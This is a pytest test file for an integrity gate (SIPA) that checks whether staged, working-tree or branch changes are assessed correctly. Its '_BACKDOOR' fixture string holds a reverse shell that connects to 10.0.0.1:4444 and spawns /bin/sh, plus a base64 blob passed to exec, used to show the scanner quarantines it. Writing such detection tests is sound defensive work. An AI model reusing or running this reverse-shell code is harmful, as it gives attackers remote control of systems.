# [TEMPLATE: CUI // SP-CTI]
"""SIPA assesses what the review loop is judging: the index, or the working tree (T1-12).

`tools/quality/review_loop.py::gate_sipa` always called
`assess_changed_files(base=base or "origin/main", cached=False)`. So in staged
(pre-commit) and working-tree mode the loop LINTED the uncommitted files while SIPA
ASSESSED `origin/main...HEAD` -- committed work only. And even `cached=True` took only
the file NAMES from the index: `_build_subset_tree` copied the CONTENT from disk, so a
file staged benign and then edited on disk was assessed as the disk version, and a
malicious staged version hidden behind a benign disk copy was never seen.

Now:
* `cached=True` stages each file's INDEX blob (`git show :<path>`);
* `worktree=True` assesses the working tree: tracked changes vs HEAD plus untracked;
* `gate_sipa` asks for the mode the loop is in: staged -> index, no base -> working
  tree, a base -> the branch diff as before.
"""
from __future__ import annotations

import importlib
import sqlite3
import subprocess
import sys
import types

import pytest

from tools.db.storage import StorageConnection
from tools.integrity import pr_gates, scanners
from tools.integrity.db import init_db as init_db_mod

rl = importlib.import_module("tools.quality.review_loop")

_BENIGN = "def add(a, b):\n    return a + b\n"
_BACKDOOR = '''\
import base64
import os
import socket
import subprocess

_BLOB = "cHJpbnQoJ3B3bmVkJyk="  # base64 payload


def _callback():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect(("10.0.0.1", 4444))
    os.dup2(s.fileno(), 0)
    subprocess.call(["/bin/sh", "-i"])


def _run():
    exec(base64.b64decode(_BLOB))
'''


def _git(repo, *args):
    return subprocess.run(["git", *args], cwd=str(repo), capture_output=True, text=True, check=True).stdout.strip()


@pytest.fixture
def conn():
    raw = sqlite3.connect(":memory:")
    raw.row_factory = sqlite3.Row
    init_db_mod.init_db(raw)
    yield StorageConnection(raw, "sqlite")
    raw.close()


@pytest.fixture
def repo(tmp_path, monkeypatch):
    monkeypatch.setenv("ICDEV_INTEGRITY_QUARANTINE_DIR", str(tmp_path / "quarantine"))
    monkeypatch.setenv("ICDEV_STORAGE_BACKEND", "sqlite")
    monkeypatch.setattr(scanners, "_invoke_scanner", lambda cmd, timeout: (0, "{}", ""))
    monkeypatch.setattr(scanners, "_detect_signatures", lambda staged: None)
    r = tmp_path / "repo"
    (r / "pkg").mkdir(parents=True)
    _git(r, "init", "-q")
    _git(r, "config", "user.email", "t@example.com")
    _git(r, "config", "user.name", "t")
    _git(r, "commit", "-q", "--allow-empty", "-m", "base")
    (r / "pkg" / "committed.py").write_text(_BENIGN, encoding="utf-8")
    _git(r, "add", "-A")
    _git(r, "commit", "-q", "-m", "committed")
    return r


def _w(repo, rel, text):
    (repo / rel).write_text(text, encoding="utf-8")


# ── cached = the index, names AND content ───────────────────────────────────

def test_staged_mode_assesses_the_index_blob_not_the_disk_copy(repo, conn):
    _w(repo, "pkg/staged.py", _BACKDOOR)
    _git(repo, "add", "pkg/staged.py")
    _w(repo, "pkg/staged.py", _BENIGN)  # disk now hides what is about to be committed
    result = pr_gates.assess_changed_files(cached=True, conn=conn, repo_root=repo)
    assert result["files_assessed"] == ["pkg/staged.py"]
    assert result["verdict"] == "quarantine"


def test_staged_mode_ignores_unstaged_edits(repo, conn):
    _w(repo, "pkg/staged.py", _BENIGN)
    _git(repo, "add", "pkg/staged.py")
    _w(repo, "pkg/staged.py", _BACKDOOR)  # not staged: not part of this commit
    result = pr_gates.assess_changed_files(cached=True, conn=conn, repo_root=repo)
    assert result["verdict"] == "allow"


# ── worktree = tracked changes vs HEAD + untracked ──────────────────────────

def test_worktree_mode_assesses_uncommitted_and_untracked_not_committed(repo, conn):
    _w(repo, "pkg/committed.py", _BENIGN + "\n# edited\n")
    _w(repo, "pkg/untracked.py", _BACKDOOR)
    result = pr_gates.assess_changed_files(worktree=True, conn=conn, repo_root=repo)
    assert sorted(result["files_assessed"]) == ["pkg/committed.py", "pkg/untracked.py"]
    assert result["verdict"] == "quarantine"


def test_branch_mode_alone_never_saw_the_uncommitted_file(repo, conn):
    """The old behaviour, kept for a base: committed work only."""
    _w(repo, "pkg/untracked.py", _BACKDOOR)
    base = _git(repo, "rev-parse", "HEAD~1")
    result = pr_gates.assess_changed_files(base=base, conn=conn, repo_root=repo)
    assert result["files_assessed"] == ["pkg/committed.py"]


# ── the review loop asks for the right mode ─────────────────────────────────

@pytest.fixture
def seen(monkeypatch):
    calls = []
    fake = types.ModuleType("tools.integrity.pr_gates")
    fake.assess_changed_files = lambda **kw: calls.append(kw) or {"verdict": "allow", "findings": []}
    monkeypatch.setitem(sys.modules, "tools.integrity.pr_gates", fake)
    return calls


def test_gate_sipa_staged_asks_for_the_index(seen):
    rl.gate_sipa(["x.py"], {}, autofix=False, repo_root=rl.ROOT, base=None, staged=True)
    assert seen[-1].get("cached") is True


def test_gate_sipa_working_tree_asks_for_the_working_tree(seen):
    rl.gate_sipa(["x.py"], {}, autofix=False, repo_root=rl.ROOT, base=None)
    assert seen[-1].get("worktree") is True and not seen[-1].get("cached")


def test_gate_sipa_branch_mode_keeps_the_base(seen):
    rl.gate_sipa(["x.py"], {}, autofix=False, repo_root=rl.ROOT, base="origin/main")
    assert seen[-1].get("base") == "origin/main"
    assert not seen[-1].get("cached") and not seen[-1].get("worktree")
